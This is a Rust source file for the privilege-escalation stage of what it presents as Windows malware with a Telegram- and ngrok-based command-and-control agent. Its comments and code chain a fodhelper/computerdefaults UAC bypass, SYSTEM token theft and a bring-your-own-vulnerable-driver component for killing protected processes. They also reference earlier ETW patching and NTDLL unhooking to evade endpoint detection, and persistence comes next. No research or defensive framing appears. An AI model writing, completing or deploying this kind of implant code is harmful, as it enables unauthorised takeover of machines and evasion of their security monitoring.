#![allow(dead_code, unused_imports, unused_variables)]
//! # Privilege Escalation Module
//!
//! ## Phase 5.5 in `staged_stealth_init()` — runs AFTER:
//!   - ETW patch (Phase 4) → token ops won't be logged
//!   - NTDLL unhook (Phase 5) → registry/process calls go through clean stubs
//!
//! ## Sub-modules:
//!   - `uac_bypass` — Auto-elevate via fodhelper/computerdefaults registry hijack
//!   - `token_steal` — OpenProcessToken + DuplicateTokenEx for SYSTEM impersonation
//!
//! The `driver/` sub-directory contains the standalone BYOVD binary (Warsaw_PM).
//! It is NOT compiled as a Rust module — it has its own `main.rs` for standalone use.
//! The BYOVD IOCTL interface is consumed by `token_steal` when kernel-level
//! access is needed (e.g., killing PPL processes).

pub mod uac_bypass;
pub mod token_steal;
pub mod byovd;

use log::{info, warn, debug};

/// Run the full Phase 5.5 privilege escalation chain.
///
/// Called from `staged_stealth_init()` between Phase 5 (NTDLL unhook) and
/// Phase 6 (persistence). Returns `true` if we achieved elevation.
pub async fn run_phase_5_5(has_enterprise_edr: bool) -> bool {
    info!("  Phase 5.5: Privilege Escalation starting...");

    // Step 1: Check current integrity level
    let level = uac_bypass::check_integrity_level();
    info!("    Current integrity: {:?}", level);

    match level {
        uac_bypass::IntegrityLevel::High | uac_bypass::IntegrityLevel::System => {
            info!("    Already elevated — skipping UAC bypass");
            // Still grab a token handle for later use
            #[cfg(target_os = "windows")]
            {
                if let Ok(token) = token_steal::steal_own_elevated_token() {
                    info!("    Elevated token captured (handle stored)");
                    token_steal::store_elevated_token(token);
                }
            }
            return true;
        }
        _ => {
            info!("    Medium/Low integrity — attempting UAC bypass");
        }
    }

    // Step 2: Check UAC settings — skip if Always Notify
    #[cfg(target_os = "windows")]
    {
        let uac_config = uac_bypass::check_uac_settings();
        if uac_config.always_notify {
            warn!("    UAC set to Always Notify — bypass will trigger prompt, skipping");
            return false;
        }
        if !uac_config.enabled {
            info!("    UAC disabled — we're effectively elevated");
            return true;
        }

        debug!("    UAC config: consent={}, secure_desktop={}", 
               uac_config.consent_behavior, uac_config.secure_desktop);
    }

    // Step 3: Select and execute bypass method based on EDR presence
    #[cfg(target_os = "windows")]
    {
        let result = uac_bypass::auto_select_bypass(has_enterprise_edr).await;
        match result {
            Ok(()) => {
                info!("    UAC bypass succeeded");
                uac_bypass::cleanup_bypass_artifacts();

                // CRITICAL: medium parent MUST exit now.
                // The elevated child (HIGH integrity) is the real C2 agent.
                // If both run: two Telegram pollers fight (TerminatedByOtherGetUpdates),
                // two ngrok tunnels, two Telegram startup notifications.
                // std::process::exit(0) is clean — kernel reclaims all WinAPI handles.
                info!("    Medium parent exiting — elevated child is primary agent");
                std::process::exit(0);
            }
            Err(e) => {
                warn!("    All UAC bypass methods failed: {}", e);
                // CRITICAL: always cleanup — keys written before launch attempt.
                uac_bypass::cleanup_bypass_artifacts();
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        info!("    Privilege escalation: Windows-only (skipped)");
    }

    false
}
